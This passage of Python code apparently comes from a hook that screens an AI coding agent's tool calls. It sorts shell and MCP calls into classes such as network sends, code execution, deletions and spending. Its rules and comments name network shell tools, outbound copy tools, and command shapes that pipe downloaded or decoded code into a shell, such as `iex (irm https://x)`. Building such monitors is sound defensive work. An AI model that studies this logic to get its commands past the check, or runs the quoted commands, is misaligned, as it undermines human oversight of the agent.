_NC_VALUE = frozenset({"-p", "-s", "-w", "-x", "-X", "-i", "-q", "-e", "-c", "-W", "-O", "-I",
                       "-T", "-V", "-M", "-m", "--source", "--source-port", "--wait",
                       "--proxy", "--proxy-type", "--exec", "--sh-exec", "--lua-exec"})
#: A socat address that connects OUT: TCP:host:port, OPENSSL:host:port, ...
_SOCAT_OUT = re.compile(r"(?i)^(?:tcp[46]?(?:-connect)?|udp[46]?(?:-connect|-sendto)?"
                        r"|openssl(?:-connect)?|ssl|socks4a?|socks5|proxy(?:-connect)?)"
                        r":([^:,]+)")


def _net_tool_hosts(base: str, args: list[str]) -> list[str] | None:
    """The hosts a raw-socket tool connects to; None when it only listens."""
    if base == "socat":
        outbound = [m.group(1).strip("[]") for m in (_SOCAT_OUT.match(a) for a in args) if m]
        return outbound or None  # only listeners and files: nothing connects out
    if base != "telnet" and any(a in ("-l", "--listen", "-z", "--zero") or (
            a.startswith("-") and not a.startswith("--") and ("l" in a[1:] or "z" in a[1:]))
            for a in args):
        # A listener, or `-z` zero-I/O port probe (`nc -zv github.com 443`): nothing is
        # sent. telnet's -l is a login name, not a listener.
        return None
    valued = _NC_VALUE | {"-l", "-n", "-b"} if base == "telnet" else _NC_VALUE
    i = 0
    while i < len(args):
        a = args[i]
        if a in valued:
            i += 2
            continue
        if a.startswith("-"):
            i += 1
            continue
        return [a]
    return []


_COPY_TOOLS = ("scp", "sftp", "rsync", "ftp", "lftp", "pscp")
_REMOTE_SPEC = re.compile(r"^(?:[^@/\s]+@)?(\[[0-9A-Fa-f:]+\]|[A-Za-z0-9_.-]{2,}):(?!//)")


#: scp/rsync options whose value is the next word.
_COPY_VALUE = frozenset({"-P", "-i", "-o", "-F", "-c", "-l", "-S", "-J", "-e", "-f", "-T",
                         "--rsh", "--port", "--exclude", "--include", "--filter",
                         "--files-from", "--password-file", "--exclude-from",
                         "--include-from", "--log-file", "--temp-dir", "--partial-dir"})


def _remote_host(word: str) -> str:
    """The host of a remote copy spec (`user@host:path`, `host::module`, `rsync://host/`),
    or "" for a local path (a drive letter is never a host)."""
    if "://" in word:
        return _url_host(word)
    m = _REMOTE_SPEC.match(word)
    return m.group(1) if m else ""


def _copy_targets(base: str, args: list[str]) -> list[str]:
    """The remote hosts a copy tool SENDS to. scp/rsync/pscp copy into their LAST
    operand, so a remote source is a download (fifth review, 2026-11-24: `scp
    root@github.com:/x .` read as a send); sftp/ftp/lftp can put files, so any
    remote they open counts."""
    operands = []
    i = 0
    while i < len(args):
        a = args[i]
        name = a.split("=", 1)[0]
        if a.startswith("-"):
            i += 2 if (a in _COPY_VALUE or (name in _COPY_VALUE and "=" not in a)) else 1
            continue
        operands.append(a)
        i += 1
    if base in ("scp", "rsync", "pscp"):
        operands = operands[-1:]
    return [h for h in (_remote_host(o) for o in operands) if h]


_MCP_READ_MARKERS = ("_list", "_get", "_search", "_status", "_view", "_stats", "_count",
                     "_health", "_recall", "_query", "_inspect", "_leaderboard")
_MCP_SPEND_MARKERS = ("launch_gpu", "hetzner_provision", "hetzner_destroy", "hetzner_reboot",
                      "vast_selfserve", "gpu_cluster_provision", "gpu_cluster_teardown",
                      "deploy_cloud", "deploy_model", "deploy_remote", "teardown_cloud",
                      "cloud_signup", "gpu_instance")


def _first_url(value) -> str:
    """The first http(s) URL anywhere in a tool's arguments (URL may be nested)."""
    if isinstance(value, str):
        return value if value.startswith(("http://", "https://")) else ""
    if isinstance(value, dict):
        for key in ("url", "endpoint", "uri", "target", "base_url", "path"):
            if key in value:
                hit = _first_url(value[key])
                if hit:
                    return hit
        for child in value.values():
            hit = _first_url(child)
            if hit:
                return hit
    if isinstance(value, (list, tuple)):
        for child in value:
            hit = _first_url(child)
            if hit:
                return hit
    return ""


def _classify_mcp(server: str, name: str, tool_input: dict) -> tuple[str, str]:
    n = name.lower()
    desc = f"mcp:{server}:{name}"
    if n in ("set_secret", "delete_secret", "workspace_secrets_set", "workspace_secrets_delete"):
        return "secret.write", desc
    if n in ("send_email", "send_user_email", "mail_send", "workspace_mail_send"):
        return "net.send", desc
    if n in ("decisions_answer",):
        return "decisions_answer", desc
    if n == "desk_command":
        return "desk_command", desc
    if n.startswith("http_"):
        url = _first_url(tool_input)
        verb = n[5:]
        writing = verb in ("post", "put", "delete", "patch")
        if not writing:
            return "read", desc
        # A POST with no URL names no external target (the call cannot leave the
        # host); loopback/private/fleet hosts never leave it either.
        if not url:
            return "http.local", desc
        return ("http.local" if _host_local(_url_host(url)) else "net.send"), desc
    if n.startswith("fs_delete"):
        return "fs.delete", desc
    if n == "git_push":
        return "git.push", desc
    if n == "ops_run" or n.startswith("platform_ops"):
        return "exec", desc
    if any(m in n for m in _MCP_SPEND_MARKERS):
        return "spend", desc
    if n.startswith(("recall", "remember", "read", "query", "graph_", "code_")) or any(
            m in n for m in _MCP_READ_MARKERS):
        return "read", desc
    return "exec", desc


def _url_loopback(url: str) -> bool:
    """Kept for callers/tests: loopback OR a private/fleet host (see _host_local)."""
    return _host_local(_url_host(url))


def _steps_from_text(text: str, cwd: str, command_text: str, config: dict | None,
                     depth: int, powershell: bool,
                     heredoc_masked: str | None = None) -> tuple[list[Step], str]:
    steps: list[Step] = []
    running_cwd = cwd
    if heredoc_masked is None:
        heredoc_masked, _bodies = _mask_heredocs(text)
    for inner in _substitutions(heredoc_masked):
        sub_steps, _ = _steps_from_text(inner, cwd, command_text, config, depth + 1, powershell)
        steps.extend(sub_steps)
    split_masked = _mask_quotes(_mask_substitutions(heredoc_masked))
    prev_end = 0
    for start, end in _step_spans(text, split_masked):
        # Spans decide WHERE a step ends; the content keeps its quoting and its
        # substitutions (an argument the shell sees), and drops heredoc bodies
        # (text that is written, not run).
        separator = split_masked[prev_end:start].strip()
        pipe_in = separator in ("|", "|&")
        # The split eats a lone `&`; in PowerShell a statement opening with it is
        # the CALL operator, so `& "curl.exe" ...` runs the program its string names.
        called = powershell and separator.endswith("&") and not separator.endswith("&&")
        prev_end = end
        original = heredoc_masked[start:end]
        called = called or (powershell
                            and original.lstrip(" \t\r\n(){};!|").startswith("&"))
        segment = _strip_noise(original)
        if not segment or not segment.strip("_ \t\r\n"):
            continue
        tokens = _split_tokens(segment, powershell)
        assigns: list[tuple[str, str]] = []
        while tokens and _ASSIGN.match(tokens[0]):
            name, _, val = tokens[0].partition("=")
            assigns.append((name, val))
            tokens = tokens[1:]
        if not tokens:
            continue
        argv, inner, env_assigns = _resolve_wrappers(tokens)
        assigns.extend(env_assigns)
        if pipe_in and _reads_stdin_code(tokens):
            # `... | bash`, `| python -`, `| iex`, `| pwsh -c -`: the pipe's output
            # is the script.
            steps.append(_make("net.send", segment, tokens, running_cwd,
                               "net:send:stdin-code", assignments=tuple(assigns)))
        if inner is not None:
            wrapper = _program_word(tokens)
            if wrapper == "eval":
                inner = _emitter_body(inner) or inner
            ps_single_quoted = (wrapper in _SHELLS_PS
                                and bool(_PS_SINGLE_QUOTED_CMD.search(segment)))
            if depth >= _MAX_DEPTH or _dynamic_code(inner, wrapper,
                                                    single_quoted=ps_single_quoted,
                                                    outer_ps=powershell):
                # Code this call runs but the line does not show: `bash -c "$X"`,
                # `eval "$(... | base64 -d)"`, `iex (irm https://x)`, or a nesting too
                # deep to follow. Judged as leaving the machine (fourth review,
                # 2026-11-24; a second-level `bash -c` used to read as `exec:sh`).
                steps.append(_make("net.send", segment, tokens, running_cwd,
                                   "net:send:dynamic-code", assignments=tuple(assigns)))
                if depth >= _MAX_DEPTH:
                    continue
            inner_ps = (True if wrapper in _SHELLS_PS or wrapper in ("iex", "invoke-expression")
                        else False if wrapper in _SHELLS else powershell)
            sub_steps, last_cwd = _steps_from_text(inner, running_cwd, command_text, config,
                                                   depth + 1, inner_ps)
            steps.extend(sub_steps)
            running_cwd = last_cwd
            continue
        if not argv:
            continue
        step = _classify(argv, segment, running_cwd, assigns, command_text, config, depth,
                         prior=steps, powershell=powershell, called=called)
        steps.append(step)
        # Shell writes the command itself performs: `> file`, `tee f`, `sed -i f`.
        for target in _redirect_targets(segment):
            steps.append(_edit_step(target, segment, running_cwd, config, assigns))
        steps.extend(_extra_edits(argv, segment, running_cwd, config, assigns))
        if step.cls == "cd" and step.resolved:
            running_cwd = step.resolved
    return steps, running_cwd


def parse(payload: dict, config: dict | None = None) -> Parsed:
    """Parse a Claude Code PreToolUse payload into typed steps + descriptors."""
    if not isinstance(payload, dict):
        raise ValueError("payload is not an object")
    tool = payload.get("tool_name")
    if not isinstance(tool, str) or not tool:
        raise ValueError("payload has no tool_name")
    tool_input = payload.get("tool_input") or {}
    if not isinstance(tool_input, dict):
        raise ValueError("tool_input is not an object")
    cwd = payload.get("cwd") or os.getcwd()
    if not isinstance(cwd, str):
        cwd = os.getcwd()
    command = ""

    if tool in SHELL_TOOLS:
        command = tool_input.get("command") or ""
        if not isinstance(command, str):
            raise ValueError("command is not a string")
        if not command.strip():
            return Parsed(tool=tool, command="", argv0="")
        masked_command, code_bodies = _mask_heredocs(command)
        steps, _ = _steps_from_text(command, cwd, masked_command, config, 0,
                                    tool == "PowerShell", masked_command)
        # A heredoc fed to a shell is a SCRIPT this call runs: parse its body as
        # commands so a delete hidden behind `bash <<EOF` is judged. One fed to
        # python, node, perl ... is code in THAT language, judged like `python -c`.
        # Read as shell it judged nothing real (a `requests.post` to any host was
        # allowed) and called a backtick in a Python string a computed program
        # (2026-11-24: false G5 cards for local edit scripts).
        for body, interpreter in code_bodies:
            if not body.strip():
                continue
            if interpreter not in _SHELLS and interpreter not in _SHELLS_PS:
                if _code_sends(body):
                    steps.append(_make("net.send", body, [interpreter, "-"], cwd,
                                       "net:send:heredoc-code"))
                continue
            body_masked, _nested = _mask_heredocs(body)
            body_steps, _cwd = _steps_from_text(body, cwd, body, config, 0,
                                                interpreter in _SHELLS_PS, body_masked)
            steps.extend(body_steps)
        descriptors: list[str] = []
        classes: list[str] = []
        for s in steps:
            if s.descriptor and s.descriptor not in descriptors:
                descriptors.append(s.descriptor)
            if s.cls not in classes:
                classes.append(s.cls)
        argv0 = _base(steps[0].argv[0]) if steps and steps[0].argv else ""
        return Parsed(tool=tool, command=command, argv0=argv0, steps=tuple(steps),
                      descriptors=tuple(descriptors), classes=tuple(classes))

    if tool in EDIT_TOOLS:
        path = (tool_input.get("file_path") or tool_input.get("notebook_path")
                or tool_input.get("path") or "")
        if not isinstance(path, str) or not path:
            raise ValueError("edit tool without a file path")
        path_cls, resolved = classify_path(path, cwd, config)
        step = Step(cls="fs.edit", raw=tool, argv=(tool.lower(), path), cwd=cwd,
                    descriptor=f"fs:edit:{path_cls}", target=path, resolved=resolved,
                    path_cls=path_cls)
        return Parsed(tool=tool, command=path, argv0=tool.lower(), steps=(step,),
                      descriptors=(step.descriptor,), classes=("fs.edit",))

    if tool in READ_TOOLS:
        step = Step(cls="read", raw=tool, argv=(tool.lower(),), cwd=cwd,
                    descriptor=f"read:{tool.lower()}")
        return Parsed(tool=tool, command="", argv0=tool.lower(), steps=(step,),
                      descriptors=(step.descriptor,), classes=("read",))

    if tool.startswith("mcp__"):
        parts = tool.split("__")
        server = parts[1] if len(parts) > 1 else ""
        name = "__".join(parts[2:]) if len(parts) > 2 else ""
        cls, desc = _classify_mcp(server, name, tool_input)
        step = Step(cls=cls, raw=tool, argv=(tool,), cwd=cwd, descriptor=desc)
        return Parsed(tool=tool, command=tool, argv0=tool, steps=(step,),
                      descriptors=(desc,), classes=(cls,))

    step = Step(cls="exec", raw=tool, argv=(tool,), cwd=cwd, descriptor=f"exec:{tool.lower()}")
    return Parsed(tool=tool, command="", argv0=tool.lower(), steps=(step,),
                  descriptors=(step.descriptor,), classes=("exec",))
